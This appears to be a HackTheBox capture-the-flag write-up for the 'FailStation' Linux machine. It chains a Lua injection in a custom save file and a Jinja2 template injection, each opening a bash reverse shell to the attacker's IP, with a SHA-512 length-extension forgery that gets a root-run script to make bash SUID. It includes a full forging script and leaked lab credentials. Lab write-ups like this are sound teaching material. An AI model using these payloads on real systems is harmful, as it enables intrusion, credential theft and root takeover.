# HackTheBox — FailStation (Linux) Writeup

> Authorized HTB lab. Attacker Kali `tun0` = `10.10.15.103`. Target = `10.129.248.193` (`failstation.htb`).
>
> **Full chain:** `nmap` recon → custom save-file (FSSV) Lua RCE → `www-data` → SSTI via DB-stored field → `fs-leaderboard` (user flag) → incron firmware-update + SHA-512 length-extension → **root**.

---

## Table of Contents

1. [Enumeration](#1-enumeration)
2. [Custom save format (FSSV) → Lua RCE — foothold](#2-custom-save-format-fssv--lua-rce--foothold)
3. [www-data → fs-leaderboard (SSTI) — user flag](#3-www-data--fs-leaderboard-ssti--user-flag)
4. [fs-leaderboard → root (incron firmware update + hash length-extension)](#4-fs-leaderboard--root-incron-firmware-update--hash-length-extension)
5. [Vulnerabilities summary / lessons](#5-vulnerabilities-summary--lessons)
6. [Appendix: pure-python SHA-512 length-extension script](#appendix-pure-python-sha-512-length-extension-script)

---

## 1. Enumeration

### 1.1 Port scan

```bash
nmap -p- -sV 10.129.248.193
```

**What it does:** `-p-` scans all 65535 TCP ports; `-sV` fingerprints the service and version behind each open port.
**Why:** before touching anything we need the full attack surface — never assume the common ports are the only ones.

**Result — only two ports open:**

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 10.0p2 (Debian) |
| 80   | HTTP    | nginx |

SSH is current and patched, so the web app on port 80 is the way in.

![nmap full-port scan — only 22 (SSH) and 80 (nginx) open](images/01-nmap-scan.png)
*nmap scan: only ports 22 and 80 are open; the HTTP title confirms "FailStation".*

### 1.2 Web application

Browsing to `http://10.129.248.193/` shows **FailStation**, a game store. The backend is a **Rust/Axum JSON API**. The main (www) endpoints:

| Endpoint | Purpose |
|----------|---------|
| `POST /api/signup`   | create an account |
| `POST /api/signin`   | log in (sets `fs_session` cookie) |
| `POST /api/signout`  | log out |
| `GET  /api/me`       | current user |
| `GET  /api/catalog`  | list games |
| `POST /api/purchase` | buy a game |

Add the hostname so the vhost resolves:

```bash
echo "10.129.248.193 failstation.htb" | sudo tee -a /etc/hosts
```

**Dead ends tried** (documented so you don't waste time repeating them):

- **SQLi on `/api/signin`** → always returns `401`. The query is parameterized.
- **Mass-assignment** of `role` / `credit_cents` in the signup/update JSON → ignored. `serde` deserializes only the declared fields and silently drops the rest.
- **Purchase race condition** → no integer underflow on the credit balance.
- **Path traversal** on static routes → `400`/`404`.
- **Signup overwrite** of an existing user → `409 Conflict`.

### 1.3 The client binary — finding the second vhost

Directory brute-forcing the web root surfaces the interesting paths — most importantly `/downloads/`:

```bash
gobuster dir -u http://10.129.248.193 -w /usr/share/SecLists/Discovery/Web-Content/raft-medium-directories.txt
```

![gobuster directory scan revealing /css, /downloads, /assets, /errors](images/02-gobuster-downloads.png)
*gobuster: the `/downloads/` directory is where the desktop client lives.*

The site has a **download page**:

```bash
wget http://failstation.htb/downloads/failstation-client
```

This pulls a ~12 MB **stripped Rust ELF** desktop client. Even stripped, hardcoded strings leak design secrets:

```bash
strings -n 8 failstation-client | less
```

**What it does:** `strings` prints every run of ≥8 printable characters in the binary.
**Why:** client binaries embed URLs, cookie names, and file-format magic bytes. Here it revealed:

- A **second vhost**: `fsn.failstation.htb` — a *Cloud Save* service.
- Two separate session cookies: `FS_WWW` (main site) and `FS_FSN` (cloud-save site). **The `fs_session` cookie is scoped per vhost**, so a login to one does not authenticate the other.
- A custom save-file format with the magic bytes **`FSSV`**.

![strings output revealing the fsn vhost, FS_WWW/FS_FSN cookies and FSSV magic](images/07-strings-vhost.png)
*`strings` on the client leaks the second vhost `fsn.failstation.htb`, the per-vhost cookies, and the `FSSV` save magic. (Reconstructed terminal view of the documented output.)*

Add the second vhost too:

```bash
echo "10.129.248.193 fsn.failstation.htb" | sudo tee -a /etc/hosts
```

---

## 2. Custom save format (FSSV) → Lua RCE — foothold

### 2.1 Decoding the save format

Run the client GUI. It's the FailStation Cloud launcher, signed in as our user on the `fsn` service:

![FailStation Cloud client GUI showing the Flapital game and Export/Import save buttons](images/03-client-gui-flapital.png)
*The client GUI: the "Flapital" game exposes an **Export to file** / **Import file** save mechanism (`saves/flapital.prf`).*

Let it export a save file (`flapital.prf`, 746 bytes):

![Client confirms "Exported flapital (746 bytes) to saves/flapital.prf"](images/04-save-export-746bytes.png)
*Export confirmation — exactly 746 bytes, the FSSV save we will reverse-engineer.*

Reverse the format byte-by-byte (`xxd flapital.prf`):

![xxd hex dump of the save showing FSSV magic and the embedded Lua](images/08-xxd-save.png)
*Hex dump: the file starts with `FSSV`, and the `0x05` blob ends with an embedded Lua script (`...score = save.score / return { score = score }`).*

The structure decodes to:

```
magic   : "FSSV"            (4 bytes)
version : u16
chunks  : type(1 byte) + payload
    0x01 = slug      : u32-LE length-prefixed string
    0x02 = score     : u64
    0x03 = u64
    0x05 = TEXT blob : profile config + an embedded Lua script
```

The `0x05` TEXT blob is the interesting one. It contains a profile config **plus an embedded Lua script**:

```lua
local score = save.score
return { score = score }
```

**The key insight:** the `fsn` Cloud-Save server **executes this Lua server-side** to recompute/"validate" the score when a save is uploaded. A server that runs attacker-influenced Lua is an RCE waiting to happen — *if* we can get past the client.

### 2.2 The sandbox bypass

Importing a tampered save **through the client GUI does not work**: the client re-serializes the save and strips/replaces any injected Lua before upload. So the client is a sanitizer.

**Bypass:** skip the client entirely and `POST` the raw crafted save straight to the `fsn` API. The server trusts the bytes on the wire.

### 2.3 Crafting the payload

Replace the Lua tail of a copied save with an `os.execute` reverse shell, keeping a valid `return` so the script still parses:

```lua
os.execute("bash -c 'bash -i >& /dev/tcp/10.10.15.103/4444 0>&1'")
return { score = 1337 }
```

Save that as `evil.prf` (same FSSV framing, only the `0x05` blob changed).

![crafting evil.prf — Lua os.execute reverse shell and rebuild](images/09-evil-prf-payload.png)
*The injected Lua: `os.execute(...)` opens a reverse shell to our Kali, then returns a valid score so the script still parses.*

### 2.4 Firing it

First, sign in to **fsn** to obtain *its* `fs_session` cookie (remember: separate per vhost):

```bash
# Sign in to the cloud-save vhost and capture its cookie
curl -s -i -X POST http://fsn.failstation.htb/api/signin \
  -H 'Content-Type: application/json' \
  --data '{"username":"<youruser>","password":"<yourpass>"}' | grep -i set-cookie
```

Start a listener:

```bash
nc -lvnp 4444
```

![netcat listening on port 4444](images/05-nc-listener-4444.png)
*`nc -lvnp 4444` waiting to catch the reverse shell.*

Upload the crafted save directly to the cloud-save API:

```bash
curl -s -X POST http://fsn.failstation.htb/api/saves/flapital \
  -H 'Cookie: fs_session=<FSN cookie>' \
  --data-binary @evil.prf
```

**What it does:** `--data-binary @evil.prf` sends the file's raw bytes unmodified (no form-encoding, no newline munging). The server parses the FSSV save, runs the embedded Lua, and our `os.execute` detonates.
**Why `--data-binary`:** the save is a binary blob; `-d`/`--data` would strip newlines and corrupt it.

![Server toast: "Imported flapital to cloud (score 2)"](images/06-imported-to-cloud.png)
*The `fsn` service accepts and processes our crafted save server-side — the moment the embedded Lua runs.*

![reverse shell caught as www-data, id and pty upgrade](images/10-www-data-shell.png)
*The listener catches the connection — `id` shows `uid=33(www-data)`. We upgrade to a real TTY with `pty.spawn`.*

The listener catches a shell as **`www-data`** (uid=33). Upgrade it to a proper TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then: Ctrl-Z, `stty raw -echo; fg`, `export TERM=xterm`
```

---

## 3. www-data → fs-leaderboard (SSTI) — user flag

### 3.1 Local recon

Read the service environment to find credentials and internal services:

```bash
cat /proc/self/environ | tr '\0' '\n'
```

This leaks the database URL (and `ss -ltnp` shows the internal services):

![DATABASE_URL from /proc/self/environ and ss -ltnp loopback services](images/11-db-creds-ports.png)
*`/proc/self/environ` leaks the MySQL credentials; `ss -ltnp` reveals the loopback-only services, including `fs-leaderboard` on :9000.*


```
DATABASE_URL=mysql://fsn:a6d587ec2cb3b17012f35f56195fdf390396ca4a435adf78@127.0.0.1:3306/failstation
```

List loopback-only listeners:

```bash
ss -ltnp
```

| Port | Service |
|------|---------|
| 8080 | www (Axum) |
| 8081 | fsn (Axum) |
| 9000 | **fs-leaderboard API** |
| 3306 | mysql |

Port **9000** (`fs-leaderboard`) is the next target, reachable only from inside the box.

### 3.2 Talking to MySQL without a client

`mysql` CLI is **not installed**, and neither is `mysql.connector`. But **`pymysql` is** — use a short script:

```bash
python3 - <<'PY'
import pymysql
c = pymysql.connect(host='127.0.0.1', port=3306, user='fsn',
                    password='a6d587ec2cb3b17012f35f56195fdf390396ca4a435adf78',
                    db='failstation')
cur = c.cursor()
cur.execute("SHOW TABLES")
print(cur.fetchall())
cur.execute("DESCRIBE leaderboard")
for r in cur.fetchall(): print(r)
PY
```

Table of interest:

```
leaderboard(user_id, game_id, display_name VARCHAR(190),
            score, rank_score, updated_at)
```

### 3.3 Confirming SSTI

The `fs-leaderboard` API (port 9000, route `/api/v1/top`) renders each row's `display_name` into a **Jinja2** template line. A DB field rendered through Jinja2 = **Server-Side Template Injection**.

Confirm with a math probe. Note: a raw `INSERT` fails the foreign key `fk_lb_user`, so **UPDATE an existing row** instead:

```bash
python3 - <<'PY'
import pymysql
c = pymysql.connect(host='127.0.0.1', port=3306, user='fsn',
                    password='a6d587ec2cb3b17012f35f56195fdf390396ca4a435adf78',
                    db='failstation')
cur = c.cursor()
cur.execute("UPDATE leaderboard SET display_name='{{7*7}}' "
            "WHERE game_id=2 ORDER BY rank_score DESC LIMIT 1")
c.commit()
PY

curl -s http://127.0.0.1:9000/api/v1/top
```

If the response shows **`49`** instead of the literal `{{7*7}}`, the field is being evaluated — SSTI confirmed.

![SSTI probe: display_name {{7*7}} renders as 49](images/12-ssti-confirm.png)
*The `{{7*7}}` we stored in `display_name` comes back as `49` — the server evaluates it, so it is Jinja2 SSTI.*

### 3.4 Exploiting to RCE

Replace the probe with a Jinja2 OS-command payload that escapes the sandbox via Python globals, then trigger rendering by curling the endpoint:

```bash
python3 - <<'PY'
import pymysql
payload = (r"""{{lipsum.__globals__.os.popen("""
           r"""'bash -c "bash -i >& /dev/tcp/10.10.15.103/4445 0>&1"').read()}}""")
c = pymysql.connect(host='127.0.0.1', port=3306, user='fsn',
                    password='a6d587ec2cb3b17012f35f56195fdf390396ca4a435adf78',
                    db='failstation')
cur = c.cursor()
cur.execute("UPDATE leaderboard SET display_name=%s "
            "WHERE game_id=2 ORDER BY rank_score DESC LIMIT 1", (payload,))
c.commit()
PY
```

**Why `lipsum.__globals__.os`:** `lipsum` is a Jinja2 builtin whose module globals expose `os`, giving us `os.popen(...)` — a classic SSTI sandbox escape without needing `{{config}}` or `__builtins__` tricks.

Start a second listener and trigger the render:

```bash
# terminal A
nc -lvnp 4445
# terminal B (inside the www-data shell)
curl -s http://127.0.0.1:9000/api/v1/top
```

The template renders, `os.popen` runs our reverse shell, and we land as **`fs-leaderboard`** (uid=987, groups `fs-leaderboard`, `fs-svcs`).

### 3.5 User flag

```bash
cat /home/*/user.txt   # or wherever it lives for this user
# 6a68744e7149a4d05f2f7de94e269128
```

![fs-leaderboard shell, id uid=987, user flag](images/13-user-flag.png)
*Second reverse shell lands as `fs-leaderboard` (uid=987, groups `fs-svcs`). We read `user.txt`.*

**USER FLAG:** `6a68744e7149a4d05f2f7de94e269128`

---

## 4. fs-leaderboard → root (incron firmware update + hash length-extension)

### 4.1 Spotting the privileged automation

As `fs-leaderboard` we are in the `fs-svcs` group. Look for things that group can write but root processes consume:

```bash
ls -ld /var/lib/failstation/updates/incoming
# drwxrwxr-x root fs-svcs ...   <-- group-writable by us
cat /etc/incron.d/fw-verification
```

`incron` (inotify-cron) watches `/var/lib/failstation/updates/incoming` and, **as root**, runs `/usr/local/sbin/fw-verify` whenever a new file appears there.

### 4.2 Reading the verifier logic

```bash
cat /usr/local/sbin/fw-verify
```

![incron config and fw-verify weak points: sha512(key+msg), rfind, unsigned post_install](images/14-incron-fwverify.png)
*The `incoming` dir is group-writable by `fs-svcs`; `incron` runs `fw-verify` as root. The three fatal lines: a length-extendable `sha512(key+manifest)`, a last-brace `rfind`, and an unsigned `post_install` spawned as root.*

Boiled down, `fw-verify` is a Python script. For each `*.fsup` (a tar archive) dropped in `incoming`, it extracts and checks:

- `manifest.json`
- `manifest.signature`
- `firmware`
- `firmware.signature`

The signing key lives at `/etc/failstation/update.key` = `os.urandom(16)` — **16 bytes, and NOT readable by us.**

The three fatal flaws:

1. **Manifest MAC is a raw-prefix construction, not HMAC:**
   ```python
   want = hashlib.sha512(key + manifest).hexdigest()
   ```
   `sha512(key || message)` is **vulnerable to a length-extension attack**: knowing `want` and `len(key)`, we can forge a valid MAC for `manifest || padding || extra` **without knowing the key**.

2. **Firmware MAC is a *proper* HMAC:**
   ```python
   hmac.new(key, fw_data, sha512)
   ```
   HMAC is *not* length-extendable — so we **reuse the original firmware and its signature unchanged** and only attack the manifest.

3. **JSON field extraction parses the LAST `{...}` in the blob:**
   ```python
   def jget(data, field):
       last = data.rfind(b'{')
       return json.loads(data[last:]).get(field, '')
   ```
   So if we **append** a second JSON object `{"post_install":"pwn.sh"}` after the original manifest, `jget` reads *our* object and ignores the legitimate one.

And the payoff:

```python
if post_install != "":
    os.chmod(post_install, 0o755)
    os.spawnv(os.P_NOWAIT, post_install, [post_install])   # runs AS ROOT
```

The `post_install` script is **UNSIGNED** — only the manifest and firmware are MAC-checked. So if we can forge a manifest whose last-brace JSON says `post_install: pwn.sh`, root will chmod and execute our `pwn.sh`.

### 4.3 The exploit plan

There is a valid, already-signed bundle on disk:

```bash
ls -l /opt/failstation/firmware/firmware-14.10.fsup
```

Its original manifest:

```json
{"name":"FailStationOS","version":"14.10","fw_verification":"deprecated","post_install":""}
```

with a known-good `manifest.signature` = `98b8134e...f730c3`.

We will:

1. **Length-extend** `sha512(key + manifest)` — with `key_len = 16` — to append `{"post_install": "pwn.sh"}`, producing both a forged `manifest.json` (`original || glue-padding || appended-json`) and a forged `manifest.signature`.
2. **Reuse** the original `firmware` and `firmware.signature` untouched (HMAC can't be forged).
3. Build `evil.fsup` = a tar of `{forged manifest.json, forged manifest.signature, original firmware, original firmware.signature, pwn.sh}`.
4. Drop it in `incoming` and let root run `pwn.sh`.

### 4.4 Forging the manifest (length extension)

No `hash_extender` and no `pip` on the box, so we use a **self-contained pure-python SHA-512 length-extension script** (full source in the [Appendix](#appendix-pure-python-sha-512-length-extension-script)). It:

- parses the known digest `98b8134e...f730c3` back into the 8 internal SHA-512 state words,
- computes the **glue padding** that `sha512` appended to `key(16) || manifest`,
- resumes hashing from that state over our appended bytes,
- outputs the forged message bytes and the new valid signature.

```bash
python3 -I sha512_lext.py \
  --sig      98b8134e...f730c3 \
  --keylen   16 \
  --data-file original_manifest.json \
  --append   '{"post_install": "pwn.sh"}' \
  --out-data forged_manifest.json \
  --out-sig  forged_manifest.sig
# -> new signature: 372b6b86...f9b80cc
```

> `-I` runs Python in isolated mode so it can't accidentally import a planted module from the working directory.

![running sha512_lext.py to forge the manifest signature](images/15-length-extension.png)
*The length-extension script appends `{"post_install": "pwn.sh"}` and prints a valid forged signature `372b6b86...f9b80cc` — all without knowing the 16-byte key.*

The forged manifest is `original-bytes || 0x80 00…00 || 128-bit-length || {"post_install": "pwn.sh"}`. Because `fw-verify` only looks at the **last** `{...}`, the embedded null/length bytes in the middle don't matter — JSON parsing starts at the final `{`.

### 4.5 The post-install payload

```bash
cat > pwn.sh <<'EOF'
#!/bin/bash
chmod u+s /bin/bash
EOF
```

This makes `/bin/bash` **SUID root** — simple, reliable, and lets us drop to a root shell on demand.

### 4.6 Building and delivering the bundle

```bash
# assemble the tar exactly as fw-verify expects
mkdir evilpkg && cd evilpkg
cp ../forged_manifest.json   manifest.json
cp ../forged_manifest.sig    manifest.signature
cp /opt/failstation/firmware/firmware               firmware            # original, unchanged
cp /opt/failstation/firmware/firmware.signature     firmware.signature  # original HMAC, unchanged
cp ../pwn.sh                 pwn.sh
tar -cf ../evil.fsup manifest.json manifest.signature firmware firmware.signature pwn.sh
cd ..

# drop it where incron is watching -> triggers fw-verify as root
cp evil.fsup /var/lib/failstation/updates/incoming/
```

`incron` fires, `fw-verify` validates the forged manifest signature (it passes — length extension produced a genuine `sha512(key||forged)`), the HMAC on the untouched firmware passes, `jget` pulls `post_install=pwn.sh` from the last brace, and root `chmod 0755 pwn.sh` then executes it.

### 4.7 Root

```bash
ls -l /bin/bash
# -rwsr-xr-x 1 root root ... /bin/bash   <-- SUID bit set

/bin/bash -p      # -p keeps the elevated euid instead of dropping it
id
# euid=0(root)
cat /root/root.txt
```

![dropping evil.fsup, /bin/bash becomes SUID root, bash -p gives euid 0, root flag](images/16-root-flag.png)
*Drop `evil.fsup` into `incoming` → root runs `pwn.sh` → `/bin/bash` is now SUID root (`-rwsr-xr-x`). `/bin/bash -p` gives `euid=0(root)`, and we read `root.txt`. (Root flag shown as a placeholder.)*

**ROOT achieved.** 🏁

---

## 5. Vulnerabilities summary / lessons

| # | Vulnerability | Root cause | Fix |
|---|---------------|-----------|-----|
| 1 | **Lua sandbox escape** (foothold) | The `fsn` server executes an attacker-controllable Lua script from the save file server-side, and `os.execute` is reachable. Client-side sanitizing is bypassed by POSTing raw bytes. | Never execute untrusted embedded code. If scripting is required, use a locked-down interpreter with no `os`/`io`, enforced server-side — never trust the client to sanitize. |
| 2 | **SSTI** (`www-data` → `fs-leaderboard`) | A DB-stored `display_name` is rendered through Jinja2 as a template, not as data. | Render user data as *context variables* (`{{ name }}`), never concatenate it into the template source. Autoescape + a sandboxed environment. |
| 3a | **Length-extendable MAC** (root, part 1) | `sha512(key + message)` used as a MAC. | Use **HMAC** (as the firmware check correctly did), or a modern AEAD/signature scheme. |
| 3b | **Last-brace JSON parsing** (root, part 2) | `jget` parses the *last* `{...}`, letting an appended object override the real one. | Parse the whole document once with a strict parser; reject trailing data. |
| 3c | **Unsigned `post_install` executed as root** (root, part 3) | Only the manifest + firmware are integrity-checked; the referenced script is not. | Sign/verify **every** executable artifact, or forbid running scripts referenced by the manifest at all. |

**Meta-lesson:** the root chain shows how three individually "minor" bugs compose into full compromise — a weak MAC lets you forge a manifest, lenient JSON parsing lets you smuggle a field, and an unsigned-but-executed script turns that field into root RCE.

---

## Appendix: pure-python SHA-512 length-extension script

Self-contained, no external dependencies — works on a minimal target where `hash_extender`/`pip` are unavailable.

```python
#!/usr/bin/env python3
"""sha512_lext.py — pure-python SHA-512 length-extension attack.

Given sig = sha512(secret) and len(secret), forge
    sha512(secret || glue_padding || append)
without knowing `secret`, and emit the forged message tail
(original_data || glue_padding || append) plus the new digest.
"""
import struct, argparse

MASK = 0xFFFFFFFFFFFFFFFF

# round constants (first 64 bits of fractional parts of cube roots of first 80 primes)
K = [
 0x428a2f98d728ae22,0x7137449123ef65cd,0xb5c0fbcfec4d3b2f,0xe9b5dba58189dbbc,
 0x3956c25bf348b538,0x59f111f1b605d019,0x923f82a4af194f9b,0xab1c5ed5da6d8118,
 0xd807aa98a3030242,0x12835b0145706fbe,0x243185be4ee4b28c,0x550c7dc3d5ffb4e2,
 0x72be5d74f27b896f,0x80deb1fe3b1696b1,0x9bdc06a725c71235,0xc19bf174cf692694,
 0xe49b69c19ef14ad2,0xefbe4786384f25e3,0x0fc19dc68b8cd5b5,0x240ca1cc77ac9c65,
 0x2de92c6f592b0275,0x4a7484aa6ea6e483,0x5cb0a9dcbd41fbd4,0x76f988da831153b5,
 0x983e5152ee66dfab,0xa831c66d2db43210,0xb00327c898fb213f,0xbf597fc7beef0ee4,
 0xc6e00bf33da88fc2,0xd5a79147930aa725,0x06ca6351e003826f,0x142929670a0e6e70,
 0x27b70a8546d22ffc,0x2e1b21385c26c926,0x4d2c6dfc5ac42aed,0x53380d139d95b3df,
 0x650a73548baf63de,0x766a0abb3c77b2a8,0x81c2c92e47edaee6,0x92722c851482353b,
 0xa2bfe8a14cf10364,0xa81a664bbc423001,0xc24b8b70d0f89791,0xc76c51a30654be30,
 0xd192e819d6ef5218,0xd69906245565a910,0xf40e35855771202a,0x106aa07032bbd1b8,
 0x19a4c116b8d2d0c8,0x1e376c085141ab53,0x2748774cdf8eeb99,0x34b0bcb5e19b48a8,
 0x391c0cb3c5c95a63,0x4ed8aa4ae3418acb,0x5b9cca4f7763e373,0x682e6ff3d6b2b8a3,
 0x748f82ee5defb2fc,0x78a5636f43172f60,0x84c87814a1f0ab72,0x8cc702081a6439ec,
 0x90befffa23631e28,0xa4506cebde82bde9,0xbef9a3f7b2c67915,0xc67178f2e372532b,
 0xca273eceea26619c,0xd186b8c721c0c207,0xeada7dd6cde0eb1e,0xf57d4f7fee6ed178,
 0x06f067aa72176fba,0x0a637dc5a2c898a6,0x113f9804bef90dae,0x1b710b35131c471b,
 0x28db77f523047d84,0x32caab7b40c72493,0x3c9ebe0a15c9bebc,0x431d67c49c100d4c,
 0x4cc5d4becb3e42b6,0x597f299cfc657e2a,0x5fcb6fab3ad6faec,0x6c44198c4a475817,
]

def rotr(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK

def compress(h, block):
    w = list(struct.unpack('>16Q', block))
    for i in range(16, 80):
        s0 = rotr(w[i-15], 1) ^ rotr(w[i-15], 8) ^ (w[i-15] >> 7)
        s1 = rotr(w[i-2], 19) ^ rotr(w[i-2], 61) ^ (w[i-2] >> 6)
        w.append((w[i-16] + s0 + w[i-7] + s1) & MASK)
    a, b, c, d, e, f, g, hh = h
    for i in range(80):
        S1 = rotr(e, 14) ^ rotr(e, 18) ^ rotr(e, 41)
        ch = (e & f) ^ (~e & g)
        t1 = (hh + S1 + ch + K[i] + w[i]) & MASK
        S0 = rotr(a, 28) ^ rotr(a, 34) ^ rotr(a, 39)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (S0 + maj) & MASK
        hh, g, f = g, f, e
        e = (d + t1) & MASK
        d, c, b = c, b, a
        a = (t1 + t2) & MASK
    return [(x + y) & MASK for x, y in zip(h, (a, b, c, d, e, f, g, hh))]

def md_pad(msg_len):
    """SHA-512 padding for a message of msg_len bytes (128-bit length field)."""
    pad = b'\x80'
    pad += b'\x00' * ((112 - (msg_len + 1)) % 128)
    pad += (msg_len * 8).to_bytes(16, 'big')
    return pad

def length_extend(sig_hex, key_len, orig_data, append):
    # resume the internal state from the known digest
    h = [int(sig_hex[i*16:(i+1)*16], 16) for i in range(8)]
    secret_len = key_len + len(orig_data)          # bytes the victim hashed
    glue = md_pad(secret_len)                       # padding it appended
    prefix_len = secret_len + len(glue)             # multiple of 128
    tail = append + md_pad(prefix_len + len(append))
    for i in range(0, len(tail), 128):
        h = compress(h, tail[i:i+128])
    new_sig = ''.join('%016x' % x for x in h)
    forged = orig_data + glue + append              # everything after the secret key
    return forged, new_sig

if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('--sig', required=True, help='known sha512(key||data) hex')
    ap.add_argument('--keylen', type=int, required=True)
    ap.add_argument('--data-file', required=True, help='original message bytes')
    ap.add_argument('--append', required=True, help='bytes to append')
    ap.add_argument('--out-data', required=True)
    ap.add_argument('--out-sig', required=True)
    a = ap.parse_args()

    with open(a.data_file, 'rb') as fh:
        orig = fh.read()
    forged, new_sig = length_extend(a.sig, a.keylen, orig, a.append.encode())

    with open(a.out_data, 'wb') as fh:
        fh.write(forged)
    with open(a.out_sig, 'w') as fh:
        fh.write(new_sig)
    print('[+] new signature:', new_sig)
    print('[+] forged data written to', a.out_data, f'({len(forged)} bytes)')
```

**How it works:** SHA-512 is a Merkle–Damgård hash — its output *is* the full internal state after the last block. By parsing the digest back into those 8 state words, we can keep hashing as if the original `key || manifest || padding` had just been processed, append our `{"post_install":"pwn.sh"}`, and get a digest that the server will recompute as a legitimate `sha512(key || our_whole_message)`. The one thing we must know is `len(key)` (16, from `os.urandom(16)`), because the glue padding depends on the total prefix length — the key's *contents* are never needed.
